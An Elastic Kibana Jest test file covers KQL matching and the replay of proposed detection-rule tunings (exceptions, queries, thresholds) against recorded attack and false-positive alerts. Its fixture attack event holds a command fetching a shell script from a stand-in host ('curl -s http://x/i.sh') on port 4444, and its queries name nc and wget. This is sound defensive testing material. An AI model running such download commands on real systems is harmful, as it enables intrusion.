/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import { matchesKql, replayProposal } from './tuning_replay';
import type { ExceptionEntry, RuleTuningProposal } from './workflow_task';

const DOC = {
  host: { name: 'web-1' },
  'process.name': 'curl',
  'process.command_line': 'curl -s http://x/i.sh',
  'destination.port': 4444,
  'event.category': ['process', 'network'],
  'kibana.alert.threshold_result': { count: 4 },
};

describe('matchesKql', () => {
  it.each([
    ['process.name:curl', true],
    ['process.name:"curl"', true],
    ['process.name:CURL', false],
    ['host.name:web-1', true],
    ['process.name:(wget or curl)', true],
    ['process.name:(wget or nc)', false],
    ['process.name:curl and host.name:db', false],
    ['not process.name:curl', false],
    ['process.command_line:*i.sh', true],
    ['process.command_line:*nc*', false],
    ['process.command_line:"*i.sh"', false],
    ['process.name:*', true],
    ['event.category:network', true],
    ['destination.port>=4444', true],
    ['destination.port>4444', false],
    ['destination.port<1024', false],
    ['destination.port<=4444', true],
    ['*', true],
    ['*:*', true],
  ])('%s -> %s', (query, expected) => {
    expect(matchesKql(DOC, query)).toBe(expected);
  });

  it.each([
    'user.name:root',
    'not user.name:root',
    'user.name:*',
    'curl',
    'proc*:curl',
    'host:{ name:web-1 }',
    'process.name>5',
    'process.name:curl and user.name:root',
    'process.name:wget or user.name:root',
  ])('%s is unknown', (query) => {
    expect(matchesKql(DOC, query)).toBeUndefined();
  });

  it('settles on the known side', () => {
    expect(matchesKql(DOC, 'process.name:wget and user.name:root')).toBe(false);
    expect(matchesKql(DOC, 'process.name:curl or user.name:root')).toBe(true);
  });

  it('does not guess CIDR ranges', () => {
    expect(matchesKql({ 'source.ip': '10.0.0.1' }, 'source.ip:"10.0.0.0/8"')).toBeUndefined();
  });
});

const replay = (proposal: RuleTuningProposal, type = 'query') =>
  replayProposal(
    proposal,
    { type, threshold: { field: ['host.name'] } },
    { attacks: [DOC], falsePositives: [{ 'process.name': 'java', 'host.name': 'ci' }] }
  );

const except = (...entries: ExceptionEntry[]) =>
  replay({ change_type: 'exception', exception_entries: entries });

describe('replayProposal exceptions', () => {
  it.each<[ExceptionEntry, string]>([
    [{ field: 'process.name', operator: 'is', value: 'curl' }, 'hidden'],
    [{ field: 'process.name', operator: 'is_not', value: 'curl' }, 'kept'],
    [{ field: 'process.name', operator: 'matches', value: 'c?r*' }, 'hidden'],
    [{ field: 'process.name', operator: 'does_not_match', value: 'c*' }, 'kept'],
    [{ field: 'process.name', operator: 'is_one_of', values: ['nc', 'curl'] }, 'hidden'],
    [{ field: 'process.name', operator: 'is_not_one_of', values: ['nc'] }, 'hidden'],
    [{ field: 'process.name', operator: 'exists' }, 'hidden'],
    [{ field: 'process.name', operator: 'does_not_exist' }, 'kept'],
    [{ field: 'user.name', operator: 'is_not', value: 'root' }, 'not_replayable'],
    [{ field: 'user.name', operator: 'exists' }, 'not_replayable'],
    [{ field: 'user.name', operator: 'does_not_exist' }, 'not_replayable'],
    [{ field: 'process.name', operator: 'contains', value: 'c' }, 'invalid'],
    // An inherited name passes the payload lookup, so the replay has to refuse it itself.
    [{ field: 'process.name', operator: 'toString' }, 'invalid'],
    [{ field: 'process.name', operator: 'is' }, 'invalid'],
    [{ field: 'process.name', operator: 'is_one_of', values: [] }, 'invalid'],
  ])('%j -> %s', (entry, verdict) => {
    expect(except(entry).verdict).toBe(verdict);
  });

  it.each<[unknown]>([
    [null],
    [{ field: ' ', operator: 'is', value: 'curl' }],
    [{ field: 'process.name', operator: 'is', value: '' }],
    [{ field: 'process.name', operator: 'matches', value: '  ' }],
    [{ field: 'process.name', operator: 'is_one_of', values: ['curl', ' '] }],
    [{ field: 'process.name', operator: 'is_one_of', values: ['curl', 7] }],
  ])('rejects the entry %j', (entry) => {
    expect(except(entry as ExceptionEntry).verdict).toBe('invalid');
  });

  it.each(['url', 'cur', 'c?l'])('does not match curl with the glob %s', (value) => {
    expect(except({ field: 'process.name', operator: 'matches', value }).verdict).toBe('kept');
  });

  it('does not call a change kept without attacks', () => {
    const result = replayProposal(
      { change_type: 'query', proposed_query: 'process.name:curl' },
      { type: 'query' },
      { attacks: [], falsePositives: [DOC] }
    );
    expect(result.verdict).toBe('not_replayable');
  });

  it('gives no share when one false positive is unknown', () => {
    const result = replayProposal(
      { change_type: 'query', proposed_query: 'not user.name:root' },
      { type: 'query' },
      { attacks: [DOC], falsePositives: [{ 'user.name': 'root' }, { 'process.name': 'sh' }] }
    );
    expect(result.removedShare).toBeNull();
  });

  it('suppresses only when every entry matches', () => {
    const curl = { field: 'process.name', operator: 'is', value: 'curl' };
    expect(except(curl, { field: 'host.name', operator: 'is', value: 'db' }).verdict).toBe('kept');
    expect(except(curl, { field: 'host.name', operator: 'is', value: 'web-1' }).verdict).toBe(
      'hidden'
    );
  });

  it('reports the share of false positives stopped', () => {
    expect(except({ field: 'host.name', operator: 'is', value: 'ci' }).removedShare).toBe(1);
  });

  it('refuses an exception without entries', () => {
    expect(except().verdict).toBe('invalid');
  });

  it('calls a hidden attack hidden even when another is unknown', () => {
    const result = replayProposal(
      { change_type: 'query', proposed_query: 'not user.name:root' },
      { type: 'query' },
      { attacks: [{ 'process.name': 'sh' }, { 'user.name': 'root' }], falsePositives: [] }
    );
    expect(result).toMatchObject({ verdict: 'hidden', removedShare: null });
  });
});

describe('replayProposal wildcards on ip and numeric fields', () => {
  const doc = {
    'host.name': 'web-1',
    'process.name': 'java',
    'source.ip': '10.0.0.1',
    'destination.port': 8080,
  };
  const run = (proposal: RuleTuningProposal) =>
    replayProposal(proposal, { type: 'query' }, { attacks: [doc], falsePositives: [doc] });
  const exception = (...entries: ExceptionEntry[]) =>
    run({ change_type: 'exception', exception_entries: entries });
  const query = (text: string) => run({ change_type: 'query', proposed_query: text });
  const otherHost = { field: 'host.name', operator: 'is', value: 'build-agent-01' };
  const subnet = { field: 'source.ip', operator: 'matches', value: '10.0.4.*' };
  const unsupported = { verdict: 'not_replayable', removedShare: null };

  it.each(['matches', 'does_not_match'])(
    'lets no sibling decide an ip wildcard entry with %s',
    (operator) => {
      expect(exception(otherHost, { ...subnet, operator })).toMatchObject(unsupported);
    }
  );

  it.each([
    'source.ip',
    'destination.port',
    'destination.ip',
    'process.pid',
    'kibana.alert.risk_score',
    'kibana.alert.rule.revision',
    'kibana.alert.threshold_result.count',
  ])('sends a bare * entry on %s as a wildcard query', (field) => {
    expect(exception(otherHost, { field, operator: 'matches', value: '*' })).toMatchObject(
      unsupported
    );
  });

  it.each([
    'process.name:java and not (host.name:"build-agent-01" and source.ip:10.0.4.*)',
    'destination.port >= 1 and not destination.port:80*',
    'destination.port:80*',
    'process.name:java or not (host.name:db and destination.port:80*)',
    'process.name:java or destination.port:(1 or 80*)',
    'process.name:java or destination.*:80*',
    'process.name:java or destination.port >= 8*',
  ])('does not replay the query %s', (text) => {
    expect(query(text)).toMatchObject(unsupported);
  });

  it('keeps a bare * in KQL, which is an exists query', () => {
    expect(query('source.ip:* and destination.port:*')).toMatchObject({ verdict: 'kept' });
  });

  it('lets a sibling decide a CIDR value', () => {
    const cidr = { field: 'source.ip', operator: 'is', value: '10.0.4.0/24' };
    expect(exception(otherHost, cidr)).toMatchObject({ verdict: 'kept' });
  });

  it.each<ExceptionEntry>([
    { field: 'process.name', operator: 'is', value: '' },
    { field: 'process.name', operator: 'toString' },
  ])('calls a proposal with the entry %j invalid before anything else', (entry) => {
    expect(exception(subnet, entry).verdict).toBe('invalid');
  });

  it('calls a query that does not parse invalid despite the wildcard', () => {
    expect(query('source.ip:10.* and (').verdict).toBe('invalid');
  });
});

describe('replayProposal values Elasticsearch cannot parse', () => {
  const doc = {
    'host.name': 'web-1',
    'process.name': 'java',
    'source.ip': '10.0.0.1',
    'destination.port': 8080,
  };
  const run = (proposal: RuleTuningProposal) =>
    replayProposal(proposal, { type: 'query' }, { attacks: [doc], falsePositives: [doc] });
  const exception = (...entries: ExceptionEntry[]) =>
    run({ change_type: 'exception', exception_entries: entries });
  const query = (text: string) => run({ change_type: 'query', proposed_query: text });
  const otherHost = { field: 'host.name', operator: 'is', value: 'build-agent-01' };
  const unsupported = { verdict: 'not_replayable', removedShare: null };

  it.each<ExceptionEntry>([
    { field: 'source.ip', operator: 'is', value: '10.0.4.*' },
    { field: 'source.ip', operator: 'is_not', value: '10.0.4.*' },
    { field: 'source.ip', operator: 'is_one_of', values: ['10.0.0.9', '10.0.4.*'] },
    { field: 'source.ip', operator: 'is_not_one_of', values: ['10.0.0.9', '10.0.4.*'] },
    { field: 'source.ip', operator: 'is', value: '10.0.0.0/33' },
    { field: 'source.ip', operator: 'is', value: 'fe80::1%en0' },
    { field: 'destination.port', operator: 'is', value: '80*' },
    { field: 'destination.port', operator: 'is', value: '8000-8080' },
    { field: 'destination.port', operator: 'is', value: '0x50' },
    { field: 'event.severity', operator: 'is', value: 'high' },
    { field: 'file.size', operator: 'is', value: '1MB' },
    { field: 'process.exit_code', operator: 'is', value: 'x' },
    { field: 'process.thread.id', operator: 'is', value: 'x' },
    { field: 'process.parent.pid', operator: 'is', value: 'x' },
    { field: 'network.bytes', operator: 'is', value: 'x' },
    { field: 'source.bytes', operator: 'is', value: 'x' },
    { field: 'destination.bytes', operator: 'matches', value: '1*' },
    { field: 'kibana.alert.risk_score', operator: 'is', value: 'high' },
    { field: '@timestamp', operator: 'is', value: 'yesterday' },
    { field: '@timestamp', operator: 'is', value: '2026-W01-1' },
    { field: 'kibana.alert.original_time', operator: 'is', value: 'x' },
    { field: '@timestamp', operator: 'matches', value: '2026*' },
    { field: 'process.interactive', operator: 'is', value: 'yes' },
    { field: 'source.geo.location', operator: 'is', value: 'Warsaw' },
  ])('does not replay the entry %j, whatever its sibling says', (entry) => {
    expect(exception(otherHost, entry)).toMatchObject(unsupported);
  });

  it.each([
    'process.name:java and not source.ip:"10.0.4.*"',
    'destination.port >= 1 and not destination.port:"80*"',
    'destination.port >= 1 and not destination.port:"8000-8080"',
    'process.name:java or destination.port >= "abc"',
    'process.name:java or source.ip >= "10.0.4.*"',
    'process.name:java or source.ip >= "10.0.0.0/8"',
    'process.name:java or source.ip:(10.0.0.1 or "x")',
    'process.name:java or destination.port:""',
    'process.name:java or source.*:"x"',
    'process.name:java or destination.port:null',
    'process.name:java or process.name:null',
    'process.name:java or @timestamp >= "last week"',
    'process.name:java or process.interactive > false',
    'process.name:java or host:{ name:db }',
    'process.name:java or custom:{ name:db }',
    'process.name:java or null',
    'process.name:java or threat.enrichments:{ indicator.file.size:"big" }',
  ])('does not replay the query %s', (text) => {
    expect(query(text)).toMatchObject(unsupported);
  });

  it.each(['10.0.0.9', '10.0.4.0/24', '2001:db8::1', '2001:db8::/32', '::ffff:10.0.0.9'])(
    'replays the address %s',
    (value) => {
      expect(exception(otherHost, { field: 'source.ip', operator: 'is', value })).toMatchObject({
        verdict: 'kept',
      });
      expect(
        query(`process.name:java and not (host.name:db and source.ip:"${value}")`)
      ).toMatchObject({ verdict: 'kept' });
    }
  );

  it.each<[string, string]>([
    ['destination.port', '443'],
    ['destination.port', '-1.5e3'],
    ['process.interactive', 'false'],
    ['@timestamp', '2026-01-01T10:00:00.000Z'],
    ['@timestamp', 'now-7d/d'],
    ['@timestamp', '1767225600000'],
  ])('replays the value of %s: %s', (field, value) => {
    expect(exception(otherHost, { field, operator: 'is', value })).toMatchObject({
      verdict: 'kept',
    });
  });

  it.each([
    'process.name:java or destination.port:8080',
    'process.name:java or destination.port:"443"',
    'process.name:java or destination.port >= "1"',
    'process.name:java or source.ip >= "10.0.0.9"',
    'process.name:java or host.name:"10.0.*"',
    'process.name:java or threat.enrichments:{ indicator.file.size:5 }',
  ])('replays the query %s', (text) => {
    expect(query(text)).toMatchObject({ verdict: 'kept' });
  });

  it('calls an invalid proposal invalid despite the value', () => {
    const bad = { field: 'source.ip', operator: 'is', value: 'x' };
    expect(exception(bad, { field: 'process.name', operator: 'is', value: '' }).verdict).toBe(
      'invalid'
    );
  });
});

describe('replayProposal typed values are compared by meaning', () => {
  const run = (doc: Record<string, unknown>, proposal: RuleTuningProposal) =>
    replayProposal(proposal, { type: 'query' }, { attacks: [doc], falsePositives: [doc] });
  const verdicts = (field: string, actual: unknown, value: string) => {
    const doc = { [field]: actual, 'process.name': 'curl' };
    const exception = (operator: string) =>
      run(doc, {
        change_type: 'exception',
        exception_entries: [
          operator.endsWith('one_of')
            ? { field, operator, values: [value] }
            : { field, operator, value },
        ],
      }).verdict;
    const query = (text: string) =>
      run(doc, { change_type: 'query', proposed_query: text }).verdict;
    return [
      exception('is'),
      exception('is_one_of'),
      exception('is_not'),
      exception('is_not_one_of'),
      query(`not ${field}:"${value}"`),
      // An unquoted colon ends a KQL literal.
      query(`not ${field}:${value.replace(/:/g, '\\:')}`),
    ];
  };
  const same = ['hidden', 'hidden', 'kept', 'kept', 'hidden', 'hidden'];
  const different = ['kept', 'kept', 'hidden', 'hidden', 'kept', 'kept'];
  const unknown = Array(6).fill('not_replayable');
  const at = '2026-12-30T10:00:00.000Z';

  it.each<[string, unknown, string]>([
    ['destination.port', 443, '0443'],
    ['destination.port', 443, '443.0'],
    ['destination.port', 443, '4.43e2'],
    ['destination.ip', '2001:db8::1', '2001:0db8:0:0:0:0:0:1'],
    ['destination.ip', '2001:db8::1', '2001:DB8::1'],
    ['source.ip', '10.0.0.1', '::ffff:10.0.0.1'],
    ['@timestamp', at, '2026-12-30'],
    ['@timestamp', at, '2026-12-30T10:00:00Z'],
    ['@timestamp', '2026-12-30T10:00:00.999Z', '2026-12-30T10:00:00'],
    ['@timestamp', at, '2026-12-30T11:00:00+01:00'],
  ])('%s %s is the value %s', (field, actual, value) => {
    expect(verdicts(field, actual, value)).toEqual(same);
  });

  it.each<[string, unknown, string]>([
    ['destination.port', 443, '444'],
    ['destination.ip', '2001:db8::1', '2001:db8::2'],
    ['source.ip', '10.0.0.1', '10.0.0.2'],
    ['@timestamp', at, '2026-12-29'],
    ['@timestamp', at, '2026-12-30T10:00:00.001Z'],
    ['@timestamp', '2026-12-30T10:00:00.005Z', '2026-12-30T10:00:00.000Z'],
    ['@timestamp', '2026-12-31T00:00:00.000Z', '2026-12-30'],
    ['kibana.alert.risk_score', 47, '47.5'],
    ['@timestamp', '2026-12-30T10:00:01.000Z', '2026-12-30T10:00:00Z'],
  ])('%s %s is not the value %s', (field, actual, value) => {
    expect(verdicts(field, actual, value)).toEqual(different);
  });

  it.each<[string, unknown, string]>([
    // A float field may round these to one value.
    ['kibana.alert.risk_score', 47, '47.0000001'],
    ['destination.port', 2 ** 53, '9007199254740993'],
    // Forms whose rounding is not modelled.
    ['@timestamp', at, '2026-12'],
    ['@timestamp', at, '2026-12-30T10:00Z'],
    ['@timestamp', at, 'now-1d/d'],
    ['@timestamp', at, '1798624800000'],
    ['@timestamp', 1798624800000, '2026-12-30'],
  ])('cannot tell whether %s %s is %s', (field, actual, value) => {
    expect(verdicts(field, actual, value)).toEqual(unknown);
  });

  it.each<[string, RuleTuningProposal]>([
    [
      'exception',
      {
        change_type: 'exception',
        exception_entries: [
          { field: 'host.name', operator: 'is', value: 'build-01' },
          { field: 'source.ip', operator: 'is', value: '::ffff:10.0.4.0/120' },
        ],
      },
    ],
    [
      'KQL query',
      {
        change_type: 'query',
        proposed_query: 'not (host.name:build-01 and source.ip:"::ffff:10.0.4.0/120")',
      },
    ],
  ])('does not replay a block on an IPv4-mapped address in an %s', (_, proposal) => {
    const doc = { 'host.name': 'build-01', 'source.ip': '10.0.4.11' };
    // The attack is on another host, so only the rejected value can make the proposal N/A.
    const evidence = { attacks: [{ ...doc, 'host.name': 'web-01' }], falsePositives: [doc] };
    expect(replayProposal(proposal, { type: 'query' }, evidence).verdict).toBe('not_replayable');
  });

  it('cannot tell a date range from epoch values', () => {
    const proposed = 'not @timestamp >= 2027';
    expect(
      run({ '@timestamp': 1798624800000 }, { change_type: 'query', proposed_query: proposed })
        .verdict
    ).toBe('not_replayable');
  });

  it('cannot tell a float range bound that rounds onto the value', () => {
    const proposed = 'not kibana.alert.risk_score >= 47.0000001';
    expect(
      run({ 'kibana.alert.risk_score': 47 }, { change_type: 'query', proposed_query: proposed })
        .verdict
    ).toBe('not_replayable');
  });
});

describe('replayProposal other changes', () => {
  it('leaves a schedule with a gap N/A', () => {
    const proposal = {
      change_type: 'schedule',
      proposed_interval: '1h',
      proposed_from: 'now-10m',
    } as const;
    expect(replay(proposal, 'query').verdict).toBe('not_replayable');
  });

  const threshold = (value: number, field = ['host.name'], cardinality: unknown[] = []) =>
    replay(
      {
        change_type: 'threshold',
        proposed_threshold_value: value,
        proposed_threshold_field: field,
        proposed_threshold_cardinality: cardinality as [],
      },
      'threshold'
    ).verdict;

  it('fires a threshold rule at the proposed count and above', () => {
    expect(threshold(4)).toBe('kept');
    expect(threshold(5)).toBe('hidden');
  });

  it('does not replay a changed grouping or a cardinality', () => {
    expect(threshold(5, ['user.name'])).toBe('not_replayable');
    expect(threshold(5, ['host.name'], [{ field: 'user.name', value: 2 }])).toBe('not_replayable');
  });

  it('finds that a query matching everything removes nothing', () => {
    expect(replay({ change_type: 'query', proposed_query: '*' })).toMatchObject({
      verdict: 'kept',
      removedShare: 0,
    });
  });

  it.each<[RuleTuningProposal, string, string]>([
    [{ change_type: 'query', proposed_query: 'process.name: (' }, 'query', 'invalid'],
    [{ change_type: 'query', proposed_query: ' ' }, 'query', 'invalid'],
    [{ change_type: 'query', proposed_query: 'process where true' }, 'eql', 'not_replayable'],
    [{ change_type: 'query', proposed_query: 'FROM logs-*' }, 'esql', 'not_replayable'],
    [{ change_type: 'threshold' }, 'threshold', 'invalid'],
    [{ change_type: 'threshold', proposed_threshold_value: 5 }, 'threshold', 'invalid'],
    [
      { change_type: 'schedule', proposed_interval: '1h', proposed_from: 'now-2h' },
      'query',
      'not_replayable',
    ],
    [
      { change_type: 'risk_score', proposed_risk_score: 21, proposed_severity: 'low' },
      'query',
      'not_applicable',
    ],
    [{ change_type: 'schedule' }, 'query', 'invalid'],
    [{ change_type: 'risk_score' }, 'query', 'invalid'],
    [
      {
        change_type: 'threshold',
        proposed_threshold_value: 5,
        proposed_threshold_field: ['host.name'],
        proposed_threshold_cardinality: [],
      },
      'query',
      'invalid',
    ],
    [{ change_type: 'query', proposed_query: 'FROM logs-*' }, 'query', 'invalid'],
    [{ change_type: 'query', proposed_query: 'process where true' }, 'query', 'invalid'],
    [{ change_type: 'query', proposed_query: 'process.name:curl' }, 'machine_learning', 'invalid'],
    [{ change_type: 'manual' }, 'query', 'not_applicable'],
    [{ change_type: 'delete' as never }, 'query', 'invalid'],
  ])('%j on %s -> %s', (proposal, type, verdict) => {
    expect(replay(proposal, type).verdict).toBe(verdict);
  });
});
